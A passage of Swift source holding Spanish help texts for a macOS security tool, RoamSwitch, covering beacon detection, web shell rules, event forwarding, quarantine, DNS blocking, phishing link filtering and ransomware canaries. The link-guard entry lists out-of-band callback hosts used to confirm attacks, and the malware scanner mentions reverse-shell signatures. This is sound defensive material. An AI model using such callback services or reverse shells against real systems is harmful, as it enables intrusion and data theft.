                • Qué se considera periódico: conexiones TCP salientes nuevas de un programa a un destino, con al menos 12 intervalos, un intervalo medio entre 20 segundos y 15 minutos y una dispersión (coeficiente de variación) de 0,2 como máximo. Solo dice que las conexiones son periódicas y nunca nombra una causa, porque las comprobaciones de actualizaciones, los clientes de sincronización y las comprobaciones de estado también son periódicos. No cuenta UDP (QUIC), no ve un programa que mantiene una sola conexión abierta y no señala los intervalos irregulares.
                • El aviso: nombra el programa y el destino, el intervalo medio en segundos y el número de conexiones seguidas, e indica la ruta del programa, su firma (ID de equipo, o sin firmar), la dispersión, el periodo en minutos y el programa que lo inició. La misma serie se avisa como máximo una vez al día. Cuando se encuentran muchas a la vez, se anuncian 5 una por una y el resto en un aviso agrupado. Solo aviso: no se bloquea nada.
                • No se avisa desde el principio de: programas con firma válida de uno de 30 desarrolladores conocidos (navegadores, clientes de sincronización, correo y mensajería, actualizadores, herramientas de desarrollo, por ejemplo Google, Microsoft, Mozilla, Dropbox, Slack, Zoom, Tailscale, Docker, GitHub y Anthropic), los programas propios de macOS en las carpetas del sistema y los programas propios de RoamSwitch. Los ssh, scp y sftp de Apple que se conectan a intervalos a una dirección privada por el puerto 22 solo quedan en el historial de avisos. Las conexiones al destino de reenvío de eventos de RoamSwitch se avisan siempre y no se pueden detener, porque un destino que no funciona tiene que verse.
                • Detener avisos: con los botones del aviso, o escribiendo una entrada en el elemento de menú «Avisos de conexiones periódicas detenidos…». Hay tres tipos de entrada: un ID de equipo de firma (todos los programas de ese desarrollador; la firma debe ser válida), una ruta de programa (exactamente esa ruta) y un destino (nombre de host o dirección IP con puerto opcional, coincidencia exacta). El aviso tiene un botón para la empresa, uno para el programa y «Detener solo este destino».
                • Detener por destino: «Detener solo este destino» detiene la pareja formada por el programa del aviso y ese destino, es decir, solo las conexiones de ese programa a ese destino. Cuando un programa se conecta a muchos destinos, como una app que ejecuta máquinas virtuales, ya no hace falta detener todo el programa. Para un programa que el aviso no puede nombrar por ID de equipo ni por ruta (un shell, un intérprete o una herramienta de red como python o curl, o un programa desconocido), el botón detiene ese destino para todos los programas.
                • La lista de avisos detenidos muestra el nombre del desarrollador como «Nombre del desarrollador (ID de equipo …)», o «Nombre del desarrollador desconocido (ID de equipo …)» si no se encontró ninguno. El nombre se lee de la firma al añadir la entrada, solo para mostrarlo, y nunca se usa para comparar. Una entrada no caduca y se mantiene hasta que la reanude; la lista admite hasta 64 entradas y los botones de los avisos se pueden usar 20 veces al día. «Reanudar todos los avisos detenidos» en la ventana vacía la lista. Un aviso detenido no se envía ni se anota en el historial de avisos.
                • MCP: la entrada `beaconPeriodicityWatch` de `get_guard_status` incluye `userExclusionCount` y `userExclusions` (kind, value, el programa asociado, developerName, addedAt, source), solo lectura. Por MCP no se puede detener ni reanudar nada. `source` indica cómo se añadió la entrada (un botón del aviso o escrita a mano); las entradas guardadas por una versión anterior no lo tienen.
                """,
                recommendation: "Cuando aparezca un aviso, compruebe de dónde viene el programa y cuál es el destino. Si lo reconoce, detenga sus avisos con los botones del aviso. Si no, revise la ruta del programa, su firma y el programa que lo inició."
            ),
        ]
    }

    // MARK: - Features: malware & web protection

    private static func featuresEsMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_webmail_download_guard",
                title: "Protección web y correo (Análisis automático y cuarentena de descargas) (Pro)",
                summary: "Vigila con FSEvents los archivos guardados desde navegadores, Mail, Slack, Discord y similares, los comprueba con una firma estática y ClamAV, y mueve las amenazas a la bóveda de cuarentena.",
                details: """
                • Carpetas supervisadas: por defecto `~/Downloads`, `~/Desktop`, `~/Documents` y la carpeta de descargas de Mail. Añade o quita carpetas con «⚙️ Gestionar carpetas supervisadas…».
                • Origen de la descarga: se identifica mediante el atributo extendido `com.apple.quarantine` que añade macOS.
                • Comprobación en dos capas: una comprobación de firma estática en el dispositivo (frases típicas de reverse shell y similares; funciona incluso sin ClamAV) más un análisis de ClamAV. Una coincidencia de firma estática pone en cuarentena sin importar el veredicto de ClamAV, y si ClamAV no coincide, la notificación indica que podría ser un falso positivo.
                • Cuarentena: las amenazas se mueven a `~/Library/Application Support/RoamSwitch/Quarantine/` (nunca se eliminan). Si el movimiento falla, la notificación indica que la cuarentena falló y pide eliminar el archivo manualmente.
                • Archivo de prueba EICAR: la firma de prueba estándar del sector, inofensiva, no se pone en cuarentena ni se bloquea y no genera notificación; solo se registra en el historial de notificaciones (feat_notification_history).
                • Primer acceso a la carpeta: antes de la solicitud de permiso de macOS, aparece un único aviso que explica que se trata de un permiso legítimo para esta función de análisis.
                • Avisos sobre modelos en formato Pickle: consulta feat_ai_model_guard.
                """,
                recommendation: "Instala y activa ClamAV, y añade cualquier carpeta de descargas del navegador personalizada a las carpetas supervisadas."
            ),
            LocalizedEntry(
                id: "feat_web_rules",
                title: "Detección de web shells y código web malicioso (PHP / JS / JSP / ASP / .htaccess) (Pro)",
                summary: "Detecta código malicioso de la capa de aplicación web (web shells, inyectores ofuscados, PHP disfrazado de imagen, abuso de .htaccess) con un pequeño lenguaje de reglas sin expresiones regulares. Las carpetas web de desarrollo también se analizan a diario y a demanda.",
                details: """
                • Origen de las reglas: tres capas: las reglas integradas en el producto, un feed diario firmado (solo recepción; guardado en `~/Library/Application Support/RoamSwitch/web_rules.json`) y tus propias reglas (`~/Library/Application Support/RoamSwitch/rules.d/*.json`). Tus archivos de reglas solo se leen si pertenecen a ti o a root y no son escribibles por el grupo ni por otros.
                • Comprobar lo que has escrito: el JSON Schema de un archivo de reglas se puede exportar desde los ajustes con «Exportar el esquema» (`~/Library/Application Support/RoamSwitch/web_rules.schema.json`). Indícalo en tu editor para autocompletar claves y avisar de erratas. «Comprobar un archivo de reglas…» muestra, para el archivo elegido, cuántas reglas son válidas, las erratas (una clave desconocida va acompañada de la clave conocida más cercana) y qué reglas existentes sustituiría. Cuando una regla propia sustituye a una integrada o del feed con el mismo id, los ajustes lo muestran como nota, no como advertencia.
                • Detección inmediata: se aplica, en la misma inspección estática, a los archivos web guardados o modificados en las carpetas vigiladas por la Protección web y de correo (feat_webmail_download_guard). A diferencia de la edición Linux, no puede bloquear antes del acceso; todo se detecta a posteriori (no se usa EndpointSecurity).
                • Carpetas web de desarrollo: `~/Sites`, `/Library/WebServer/Documents`, `~/Herd`, `~/Library/Application Support/Herd`, `/Applications/MAMP/htdocs`, `~/Library/Application Support/Local`, `~/Local Sites`, las carpetas de la comprobación de CVE de paquetes y las vigiladas por la Protección web y de correo se analizan una vez al día y a demanda. El análisis diario no entra en `node_modules` (dependencias) ni en `.git` (la detección inmediata en carpetas vigiladas y un análisis manual de una carpeta elegida sí revisan `node_modules`). Las carpetas de prueba como `tests` y `fixtures` no están sujetas a las reglas.
                • Carpetas de sesión de PHP: el mismo análisis lee los archivos `sess_...` de las carpetas de sesión de PHP (`session.save_path` en el php.ini de Homebrew, MAMP y Herd; si no está definido, `/tmp`, `/private/var/tmp` y la carpeta temporal; `tmp/php` de MAMP). La carpeta se lista, nunca se recorre, y los archivos que no empiezan por `sess_` no se abren. Un archivo de sesión que mezcla código PHP en el valor de upload_progress es critical; uno con una etiqueta de apertura de PHP en un valor de sesión es high. Critical va a la bóveda de cuarentena; high solo se notifica.
                • Comprobación de dominios: «Comprobar dominios» en los ajustes revisa SPF, DMARC, MTA-STS y la caducidad del registro de los dominios que introduzca (hasta 20) y muestra CAA y DNSSEC a título informativo. Por defecto no consulta nada y solo se ejecuta cuando introduce dominios y pulsa el botón. El `dig` de este Mac pregunta al resolvedor por los registros TXT, CAA, DS y MX, y `curl` consulta el servidor RDAP del registro del TLD (tras leer la lista pública de IANA, que no contiene nombres de dominio) y, en un dominio con registros MX y TXT `_mta-sts`, el host mta-sts del propio dominio. El resultado solo se muestra en pantalla y no se guarda ni se programa.
                • Cuarentena: de forma predeterminada solo las detecciones critical siguen el mismo flujo que otras amenazas (se mueven a la bóveda de cuarentena; restaurar o eliminar desde «Gestionar archivos en cuarentena»). Las detecciones high solo generan notificación, el hook y una lista en los ajustes; el archivo no se toca (también puedes elegir «Poner en cuarentena critical y high» o «No poner en cuarentena (solo avisar)»). Medium y low solo se informan y quedan en el historial de notificaciones. Un archivo restaurado con «Excluir y restaurar» no vuelve a ser detectado por las reglas web (lista aparte de las exclusiones de ClamAV).
                • Hook tras la detección: coloca un ejecutable en `~/Library/Application Support/RoamSwitch/hooks/post-detection` y se ejecuta en cada detección, con JSON por la entrada estándar (condiciones: pertenecer a ti o a root, no ser escribible por el grupo ni por otros, y lo mismo la carpeta superior; se detiene a los 30 segundos).
                • Acción sobre la cuenta (desactivada por defecto): si se activa en los ajustes, para una detección cuyo archivo se movió a la bóveda de cuarentena, se desactiva el shell de inicio de sesión del propietario del archivo (no ocurre nada si se dejó una detección high o si falló la cuarentena). Requiere contraseña de administrador y no afecta al usuario con sesión iniciada, a root ni a cuentas con UID inferior a 501. El shell original se registra y se puede restaurar desde los ajustes.
                • Límites: un archivo se examina entero hasta 64 MB (uno mayor por los primeros y los últimos 4 MB, una imagen solo por los extremos) y, como se busca por secuencias fijas de palabras, no se siguen cadenas partidas, por ejemplo, componiendo nombres de variables.
                """,
                recommendation: "En un Mac con carpetas web de desarrollo, activa Pro y deja los valores predeterminados. Un archivo que consideres un falso positivo se puede restaurar desde la bóveda de cuarentena y no volverá a detectarse."
            ),
            LocalizedEntry(
                id: "feat_event_forwarding",
                title: "Reenvío de eventos (SIEM, syslog, webhook) (Pro, desactivado por defecto)",
                summary: "Reenvía los incidentes y notificaciones que RoamSwitch registró a destinos que tú mismo escribes (syslog, un archivo JSON Lines, un webhook firmado). Está desactivado por defecto y no envía nada.",
                details: """
                • Qué se envía: solo nombre del equipo, ID del evento, hora, tipo, gravedad, regla, acción realizada, ID y nombre del proceso, y un resumen. Nunca se envían el contenido de los archivos, la pantalla ni lo que escribes. RoamSwitch no tiene ningún destino propio.
                • Destinos: syslog (`udp://`, `tcp://`, `tls://`; RFC 5424 o CEF; TCP y TLS con recuento de octetos o salto de línea), un archivo JSON Lines (0600, rotado por tamaño), un webhook firmado (el curl incluido en macOS; la dirección y la clave HMAC-SHA256 se guardan en el llavero y se pasan a curl por la entrada estándar, no como argumentos).
                • TLS: se comprueban la cadena de certificados y el nombre del host, y no se envía nada si no se pueden verificar. Una CA privada se puede indicar con un archivo PEM; entonces esa CA es la única de confianza.
                • Si falla: los eventos de TCP, TLS y webhook van a una cola en disco (0600, limitada por tamaño y antigüedad, se conserva tras reiniciar) y se reintentan con una espera creciente. UDP y el archivo no se reintentan. Al cerrar la app, los eventos aún no enviados se conservan en la cola para los destinos que reintentan.
                • Seguridad: las cadenas que puede decidir un atacante, como nombres de proceso y líneas de comandos, se escapan según cada formato, y los caracteres de control como los saltos de línea pasan a `\\xNN`, de modo que no se puede colar un registro falso.
                • Ajustes: menú → Protección contra malware → «Reenvío de eventos (SIEM)…». «Enviar una prueba» comprueba los destinos antes de guardar. Solo funciona mientras haya una licencia Pro activa.
                • Diferencia con la edición Linux: los formatos, ajustes, reintentos y las clases de direcciones internas son los mismos. Los destinos por política de organización (Fleet) de la edición Linux no existen en Mac.
                • Direcciones internas: mientras «No enviar a direcciones internas (bucle invertido, LAN, enlace local, metadatos de la nube)» está activado, no se envía a un destino syslog o webhook cuya dirección sea interna (incluidas CGNAT y las locales únicas). Un nombre de host se resuelve antes de enviar, se comprueban todas las direcciones devueltas y solo se conecta a las comprobadas. Para enviar a un SIEM de la LAN, añada su dirección o CIDR en «Destinos internos permitidos de todos modos». Está activado por defecto en una configuración nueva. Una configuración cuyos destinos guardó una versión anterior se migra una vez, al abrir la app o al volver a leer los ajustes del reenvío: las direcciones internas que usa se añaden a «Destinos internos permitidos de todos modos», el ajuste se activa y las direcciones añadidas quedan en el historial de notificaciones (si ocurrió con el reenvío desactivado, la nota llega la próxima vez que empiece el reenvío). Un destino escrito como dirección se migra aunque el reenvío esté desactivado. Si un destino está escrito como nombre, el nombre se resuelve y se migra solo cuando el reenvío envía (activado y con Pro activo). Si no se puede resolver un nombre, el ajuste sigue desactivado, se le avisa una vez y se vuelve a intentar la próxima vez que empiece el reenvío. Si después lo desactiva en los ajustes, sigue desactivado.
                • Pausa de un destino: cada espera antes de reintentar se desplaza un poco. Cuando un destino TCP, TLS o webhook falla cinco veces seguidas, el envío a ese destino se pausa 30 segundos, y la pausa se duplica mientras siga fallando (hasta 10 minutos). Los eventos de ese tiempo van a la cola de reintentos, y la ventana de ajustes lo indica.
                """,
                recommendation: "Actívalo si tienes un SIEM o un servidor syslog y quieres conservar los incidentes también fuera del equipo. Para uso personal, déjalo desactivado."
            ),
            LocalizedEntry(
                id: "feat_ai_model_guard",
                title: "Aviso de descarga de un formato de modelo de IA peligroso (Pickle / PyTorch) (Pro)",
                summary: "Cuando se descarga un archivo de modelo `.pkl` / `.pickle` / `.pt` desde Hugging Face, Civitai o similar, avisa de que el formato Pickle puede ejecutar código arbitrario al cargarse, y recomienda SafeTensors / GGUF.",
                details: """
                • Detección: comprueba la extensión de los archivos descargados en las carpetas supervisadas por la Protección web y correo (feat_webmail_download_guard).
                • Riesgo: Pickle de Python puede ejecutar código arbitrario durante la deserialización, así que basta con cargar un modelo malicioso para comprometer el Mac.
                • Comportamiento: solo un aviso; el archivo no se pone en cuarentena (una coincidencia de ClamAV o de la firma estática sigue poniéndolo en cuarentena como de costumbre).
                """,
                recommendation: "No cargues modelos Pickle / PyTorch de fuentes desconocidas; usa en su lugar modelos `.safetensors` o `.gguf`."
            ),
            LocalizedEntry(
                id: "feat_quarantine_manager",
                title: "Gestión de archivos en cuarentena (bóveda, restaurar, eliminar, exclusiones de análisis)",
                summary: "Los archivos señalados por ClamAV o por la comprobación de firma estática nunca se eliminan; se conservan en la bóveda de cuarentena. El Gestor de cuarentena permite ver el motivo, restaurar a la ubicación original, eliminar permanentemente, o excluir una ruta de análisis futuros.",
                details: """
                • Abrir: «Protección contra malware (XProtect y ClamAV)» → «📦 Gestionar archivos en cuarentena…», o «📦 Abrir gestor de cuarentena…» bajo Protección web y correo.
                • Ubicación: `~/Library/Application Support/RoamSwitch/Quarantine/`, con metadatos de la ruta original, el nombre de la amenaza y el momento de la cuarentena. Nada se elimina a menos que elijas explícitamente Eliminar permanentemente.
                • Restaurar: devuelve el archivo a su ubicación original; úsalo solo cuando estés seguro de que no está infectado.
                • Excluir y restaurar: para un falso positivo confirmado, restaura el archivo y excluye esa ruta exacta de futuros análisis de ClamAV. Las exclusiones se listan en la misma ventana, en «Rutas excluidas de los análisis», donde «Quitar exclusión» las revierte.
                • Eliminar permanentemente: elimina tras una confirmación. Esto no se puede deshacer.
                • La herramienta MCP `get_quarantine_status` lista los archivos en cuarentena.
                """,
                recommendation: "Elimina los archivos que no reconozcas, y usa «Excluir y restaurar» solo para falsos positivos seguros, como tus propios scripts o binarios de desarrollo."
            ),
            LocalizedEntry(
                id: "feat_xprotect_file_safety",
                title: "Estado de Apple XProtect y comprobación de seguridad de archivo/app",
                summary: "Muestra la versión de definiciones y el estado de la protección integrada de macOS contra malware, XProtect, y comprueba si un archivo o app cualquiera está notarizado, con qué autoridad de firma, con qué Team ID y con el atributo de cuarentena de descarga. Disponible en la edición gratuita.",
                details: """
                • Abrir: «Protección contra malware (XProtect y ClamAV)» → «Apple XProtect (Detección y corrección de malware)» → «Comprobar estado de XProtect…» / «Comprobar seguridad de archivo/app…».
                • Comprobaciones: aprobado por Apple (notarizado/Gatekeeper) o no, autoridad de firma, Team ID, el atributo de cuarentena de descargas web (`com.apple.quarantine`), y la ruta.
                • Uso: antes de abrir una app por primera vez, confirma que fue firmada y notarizada por un desarrollador legítimo.
                """,
                recommendation: "Comprueba las apps de origen desconocido antes de ejecutarlas, y no abras nada que no esté aprobado ni firmado."
            ),
            LocalizedEntry(
                id: "feat_dns_threat_guard",
                title: "Protección contra amenazas DNS (Bloquear malware y C2) (Pro)",
                summary: "Aplica un resolutor DNS seguro (Quad9, Cloudflare, AdGuard, CleanBrowsing) para que las búsquedas de nombres hacia servidores C2 de malware y sitios de phishing se bloqueen ya en la etapa DNS.",
                details: """
                • Proveedores: Quad9 (9.9.9.9 / 149.112.112.112), Cloudflare Security (1.1.1.2 / 1.0.0.2), AdGuard DNS (94.140.14.14 / 94.140.15.15, también bloquea anuncios y rastreadores), CleanBrowsing Security (185.228.168.9 / 185.228.169.9).
                • Política: «Solo en Wi-Fi no seguro (Recomendado)» o «Siempre activo en todas las redes (incluidas las de confianza)».
                • Internamente: el asistente privilegiado cambia los servidores DNS del servicio de red activo y restaura la configuración DHCP/DNS manual original al volver a una red de confianza.
                • Estado: el menú muestra «🟢 DNS seguro activo» o «🏠 Red de confianza (DNS estándar del router)». Cuando no se usa el DNS seguro, indica el motivo (desactivado, esta red no llega al proveedor, usando el DNS de la VPN, el interruptor de corte bloquea el tráfico, etc.). La Auditoría de seguridad del Mac y la ventana del estado de protección muestran el mismo estado.
                • Con una VPN de WireGuard conectada: si su archivo de configuración define `DNS`, se usa el DNS de la VPN y no el DNS seguro. El bloqueo de sitios maliciosos depende del DNS de la VPN. El menú y la ventana del estado de protección muestran «Usando el DNS de la VPN»; no se envía ninguna notificación. Al desconectar, el DNS vuelve automáticamente a lo que indica su configuración de la protección contra amenazas DNS. Con una configuración sin `DNS` y con Tailscale, se sigue usando el DNS seguro.
                """,
                recommendation: "Para evitar el DNS falso en Wi-Fi público (secuestro de DNS) y los dominios maliciosos, empieza con Quad9 y la política de solo fuera de casa."
            ),
            LocalizedEntry(
                id: "feat_passive_link_guard",
                title: "Protección de enlaces (Detectar y bloquear conexiones de phishing: extensión del sistema, compatible con DoH, el modo Advertencia falla cerrado) (Pro)",
                summary: "Bloquea en el dispositivo las conexiones hacia sitios de phishing y estafa, para cualquier navegador o app, basándose en una lista de amenazas de dominios de estafa conocidos y en la detección de suplantación de marca. Funciona como una extensión del sistema de filtrado de contenido, con un «sinkhole» /etc/hosts como respaldo hasta que se apruebe la extensión.",
                details: """
                • Modos: «Desactivado», «Preguntar primero (bloquear si no hay respuesta)» y «Bloquear automáticamente los sitios de phishing evidentes (recomendado)» (predeterminado). Cambia el modo en Protección contra malware → «Protección de enlaces (detección de conexiones de phishing) (Pro)».
                • Qué se bloquea: solo los casos claros, es decir, dominios de la lista de amenazas o suplantación de un nombre de marca con caracteres, dígitos, símbolos o guiones parecidos. Los trucos de marca en un subdominio, los TLD de alto riesgo y similares se tratan como advertencias. El motor de veredicto y la lista se comparten con la edición de Linux. Una suplantación de marca se juzga así: los caracteres, dígitos y símbolos parecidos se reducen a letras ASCII similares, se quitan los guiones y otros símbolos, y el resultado se compara con el nombre de la marca. Se examina cada etiqueta del host, y un nombre en punycode (xn--) se convierte antes a Unicode. Se protegen 51 marcas. Los nombres bajo el dominio propio de una marca, y bajo dominios que solo pueden registrar instituciones (.go.jp, .lg.jp, .ac.jp, .ed.jp, .gov, .edu, .mil, .gov.uk, .ac.uk), no cuentan como suplantación de marca.
                • Extensión del sistema (recomendado): la extensión del sistema de filtrado de contenido `RoamSwitchLinkFilter` inspecciona los flujos TCP después de la resolución de nombres. Además del nombre de host resuelto por el sistema operativo, lee el SNI del ClientHello TLS, por lo que funciona incluso si el navegador usa su propio DoH / DoT. En modo bloqueo, descarta el QUIC (UDP 443), donde no se ve el SNI, para que los navegadores recurran a TCP. El primer uso requiere aprobación en Ajustes del Sistema.
                • Huella JA3: para las conexiones TLS cuyo SNI se leyó, también se calcula el hash JA3 del cliente. Las actualizaciones de la lista de amenazas no incluyen una lista JA3, así que la decisión se toma solo por el dominio.
                • Servidores de retorno de pruebas de seguridad: una conexión a servidores conocidos como interact.sh, oast.*, burpcollaborator.net, oastify.com, dnslog.cn o ceye.io solo genera una notificación. La conexión no se bloquea ni se retiene en ningún modo. Las herramientas de pruebas de seguridad usan estos servidores para confirmar que un ataque ha funcionado.
                • Modo Advertencia (falla cerrado): la conexión correspondiente se pausa y aparecen una notificación de Permitir/Bloquear y un panel en primer plano; el flujo se reanuda o se descarta según tu respuesta. Sin respuesta en unos 8 segundos, la conexión se bloquea. Ese resultado no se guarda en caché, así que el siguiente intento volverá a preguntar. Las respuestas que realmente das se recuerdan. El modo Advertencia requiere la extensión del sistema.
                • Alternativa mediante hosts: mientras la extensión no está activa, el modo bloqueo hace que el asistente privilegiado escriba los dominios como `0.0.0.0` en una sección gestionada de `/etc/hosts`.
                • Lista de amenazas: se obtiene una vez al día, solo en recepción, sin enviar identificadores, y se verifica con una clave de lista Ed25519 dedicada (distinta de la clave de actualización de la app). Desactivar la «Actualización automática» significa cero tráfico saliente; los datos incluidos y la detección de homógrafos siguen funcionando.
                • Sin Pro: el modo se guarda pero no se bloquea nada.
                • Si la extensión del sistema espera aprobación durante 10 minutos, se envía una notificación (como máximo una cada tres días). Mientras espera, el elemento Protección de enlaces del menú muestra 🟡 y «extensión del sistema pendiente de aprobación», y linkGuard en `get_guard_status` es partial (motivo system_extension_not_approved). Durante ese tiempo solo actúa la lista de /etc/hosts y no se pueden detener las conexiones de navegadores que cifran el DNS (DoH). Apruébela en Ajustes del Sistema > General > Ítems de inicio y extensiones.
                """,
                recommendation: "Mantén el bloqueo automático predeterminado y aprueba la extensión del sistema para la protección más fiable. Si una herramienta interna se bloquea por error, usa «Permitir una vez (5 min)» en la notificación."
            ),
            LocalizedEntry(
                id: "feat_link_safety_auditor",
                title: "Auditoría de seguridad de enlaces (comprobación manual, Zero Telemetry)",
                summary: "Antes de abrir una URL sospechosa, la analiza por completo en el dispositivo y puntúa su riesgo sobre 100 según homógrafos Unicode, suplantación de subdominio, TLD de alto riesgo, HTTP sin cifrar, direcciones IP en bruto, y más. Disponible en la edición gratuita.",
                details: """
                • Abrir: Protección contra malware → «🔗 Comprobar un enlace manualmente…», o la herramienta MCP `audit_url_safety`.
                • Desde MCP: la herramienta `audit_url_safety` hace el mismo análisis, de forma predeterminada solo en este Mac. Con «Permitir que las herramientas de IA (MCP audit_url_safety) comprueben también los destinos de redirección y el DNS del correo» activado en esta ventana (desactivado de forma predeterminada), también sigue las redirecciones, lee la fecha del certificado y consulta el DNS de una dirección de correo para el enlace que entrega una IA, nunca hacia una dirección interna y como máximo 10 veces por minuto.
                • Direcciones neutralizadas: puedes pegar una dirección escrita como en los informes de amenazas, por ejemplo `hxxps://example[.]com`. Se restaura a la dirección original antes del análisis.
                • Homógrafos: detecta caracteres de aspecto similar, como letras cirílicas o griegas (Punycode / `xn--`).
                • Suplantación de subdominio: analiza estructuras como `apple.com.login-verify.xyz` que incrustan el nombre de una gran marca.
                • TLD de alto riesgo: resta puntos por TLD habituales en el phishing desechable, como `.xyz`, `.top`, `.tk`, `.icu`.
                • HTTP sin cifrar e IP en bruto: avisa del HTTP sin cifrar en páginas de inicio de sesión y de las URL con dirección IP desnuda.
                • Feed de amenazas: si el host (o un dominio superior) figura en el mismo feed de amenazas que usa la protección de enlaces, el enlace se valora como peligroso y se trata como uno que esa protección bloquearía. La comprobación solo lee el archivo del feed que ya está en este Mac; no se descarga nada.
                • Alcance de la comunicación: las URL nunca se envían a una API de análisis externa, por lo que las URL confidenciales y los tokens no llegan al desarrollador ni a un servicio de análisis de terceros. Solo cuando comprueba un enlace manualmente, se envía una solicitud HEAD a la URL introducida y a los destinos de sus redirecciones para ver adónde lleva el enlace (no se descarga el cuerpo de la página y no se envían cookies ni Referer). Una redirección hacia una dirección de este Mac o de la red interna (loopback, privada, metadatos de la nube) no se sigue: el seguimiento se detiene ahí y la pantalla indica el motivo. Cuando comprueba una dirección de correo, también se consultan los registros DNS MX, SPF y DMARC del dominio.
                """,
                recommendation: "No hagas clic directamente en enlaces sospechosos del correo o del chat; compruébalos primero con la Auditoría de seguridad de enlaces."
            ),
            LocalizedEntry(
                id: "feat_ransomware_canary_guard",
                title: "Detección de ransomware mediante archivos señuelo y Air-Gap autónomo con congelación de procesos (Pro)",
                summary: "Coloca archivos señuelo (canario) ocultos en tus carpetas de usuario. En cuanto uno de ellos se modifica, elimina o renombra, corta automáticamente la red, rechaza las conexiones entrantes de compartición y pausa (SIGSTOP) el proceso sospechoso.",
                details: """
                • Archivos señuelo: cuatro en `~/Library/Application Support/RoamSwitch/CanaryGuard/`, más archivos ocultos que empiezan por `.roamswitch_security_canary_do_not_delete` en Documentos, Escritorio, Descargas y Fotos. El SHA-256 de cada archivo se registra como referencia.
                • Detección: vigilancia kqueue en tiempo real más una comprobación cada 60 segundos. Un periodo de gracia de 10 segundos por archivo evita el procesamiento duplicado de una misma ráfaga de eventos. Los archivos reales modificados en los últimos 60 segundos se registran como posiblemente afectados.
                • Respuesta automática: (1) bloqueo del cortafuegos de aplicaciones, (2) contención Air-Gap (pf bloquea todo el tráfico y se desactiva el Wi-Fi, feat_airgap_containment), (3) se rechazan las conexiones entrantes a Compartir archivos (SMB) y Compartir pantalla, (4) el proceso sospechoso se pausa con SIGSTOP en lugar de terminarse, (5) alerta urgente y ventana de emergencia en primer plano. La sesión remota (SSH) sigue activa durante el aislamiento; el bloqueo total de pf descarta las conexiones desde otros equipos.
                • Por qué pausar en vez de terminar: la red ya está cortada, así que un proceso pausado no puede causar más daño. Si fue un falso positivo, se reanuda (SIGCONT) al liberar la contención, sin pérdida de datos.
                • Recuperar los archivos: la ventana de emergencia muestra enlaces a No More Ransom y a la página de la Agencia Nacional de Policía de Japón, que reúnen herramientas de descifrado gratuitas, y un código QR del primero (el Mac no puede abrirlo mientras está aislado). Solo hay herramientas para algunas familias cuyo funcionamiento se ha analizado, y RoamSwitch no descifra archivos por sí mismo.
                • Al liberar: se restauran la red y el Wi-Fi, se reanuda el proceso pausado, y se regeneran los archivos señuelo alterados.
                • Detección genérica (análisis de entropía, Pro): detecta también el cifrado que no toca ningún archivo señuelo, a partir del contenido de lo que se escribe en `Documents`, `Desktop`, `Downloads` y `Pictures`. Cuenta un archivo cuya entropía de Shannon sobre todo el archivo es 7,92 o más, y 20 de esos archivos en 5 segundos se tratan como una ráfaga de cifrado masivo. Para detectar el cifrado solo del inicio de un archivo, o de uno de cada dos bloques de 4 KiB o más, revisa además cada ventana de 4 KiB: un archivo de 16 KiB o más con al menos dos ventanas de 7,9 o más también cuenta. Se omiten los archivos que conservan la cabecera de un formato comprimido (ZIP, PDF, JPEG y similares). La comprobación por ventanas no se aplica a la salida de compilación (`.o`, `.a`, `.rlib`, `.rmeta`, `.so`, `.dylib`, `.class`, `.pyc`, `.wasm` y similares) ni a nada dentro de una carpeta `target`. Para bloques más pequeños, además divide los primeros 256 KiB de un archivo en ventanas de 256 bytes: un archivo de 16 KiB o más cuenta cuando al menos ocho bloques de ventanas de aspecto aleatorio (7,0 o más) suman entre el 5 y el 30 % de las ventanas y se repiten a una misma distancia de cuatro ventanas o más, por ejemplo 256 bytes de cada 2 KiB. No cuenta un archivo cuyas ventanas de aspecto aleatorio forman un solo tramo, como los datos comprimidos dentro de un PDF o una base de datos. El cifrado de bloques de solo 16 bytes no lo ve ninguna de las dos comprobaciones. Para desactivar las dos comprobaciones por ventanas y conservar la del archivo entero, ejecuta `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`. Medido: ningún acierto adicional entre 3.531 archivos reales de esas carpetas. Al simular el cifrado solo del inicio y de uno de cada dos bloques (de 4 KiB o más) en 150 archivos reales, la cifra sobre todo el archivo detectó entre el 0 y el 35 %, y la comprobación por ventanas el 100 %. La comprobación de 256 bytes no tuvo ningún acierto entre 1.026.286 archivos corrientes de un Mac (apps, bibliotecas, cachés, Homebrew, carpetas de desarrollo) y detectó 150 de 150 archivos reales en una simulación que sustituyó 256 bytes de cada 2 KiB por bytes aleatorios. Cuando RoamSwitch pregunte después por «Se cambió un ajuste de detección fuera de la app», pulse «Usar el cambio»; hasta entonces sigue vigente el valor anterior.
                • Qué hace la detección genérica: las reglas de ransomware (como la detección por entropía) pausan un proceso solo cuando el proceso que escribe o uno de sus padres ejecuta código nuevo que ningún paquete instaló (puesto en el último día en una carpeta temporal, Descargas, la carpeta compartida, un volumen externo o una caché). Entonces pausan el proceso que ejecuta ese código, lo que inició y el shell interactivo de arriba; la pausa dura hasta que una persona lo reanude o lo termine. En los demás casos no detienen ningún proceso: cortan la red (Air-Gap) y envían una notificación; en algunos patrones solo registran y no cortan la red. La detección por archivos señuelo pausa el proceso que escribía cuando se pudo identificar.
                • Sin acceso total al disco: si RoamSwitch no puede leer lo que se escribió, no puede confirmar que una ráfaga de reescrituras sea cifrado. Entonces registra la ráfaga (`record_only_content_unread` en `get_incident_timeline`) y envía un aviso al día; no usa el Air-Gap ni pausa el proceso, sea cual sea el patrón de los escritores. Para que se compruebe el contenido, active RoamSwitch en Ajustes del Sistema → Privacidad y seguridad → Acceso total al disco.
                • Predeterminado: se activa automáticamente al activar Pro por primera vez. Historial de incidentes mediante la herramienta MCP `get_canary_status`. Pruébalo con seguridad con «Simulación de defensa contra ransomware (Modo prueba)» en el menú.
                • Cuántos se colocaron: el elemento del menú muestra «colocados N/M». Si no se pudo colocar ninguno, aparece ⚠️ con el motivo. Los honeytokens de credenciales funcionan igual y cuentan por qué se omitieron señuelos (ya hay un archivo real, hay un enlace simbólico, falló la escritura) en `placement` de `get_honeytoken_status`.
                """,
                recommendation: "Mantenla activada para proteger datos importantes de ransomware desconocido, y no elimines los archivos señuelo ocultos."
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "Recuperación de ransomware (extraer archivos de una instantánea previa)",
                summary: "Para volver al estado anterior al cifrado, RoamSwitch crea instantáneas locales APFS de forma periódica y permite extraer solo los archivos necesarios a otro lugar. Sus archivos actuales nunca se sobrescriben.",
                details: """
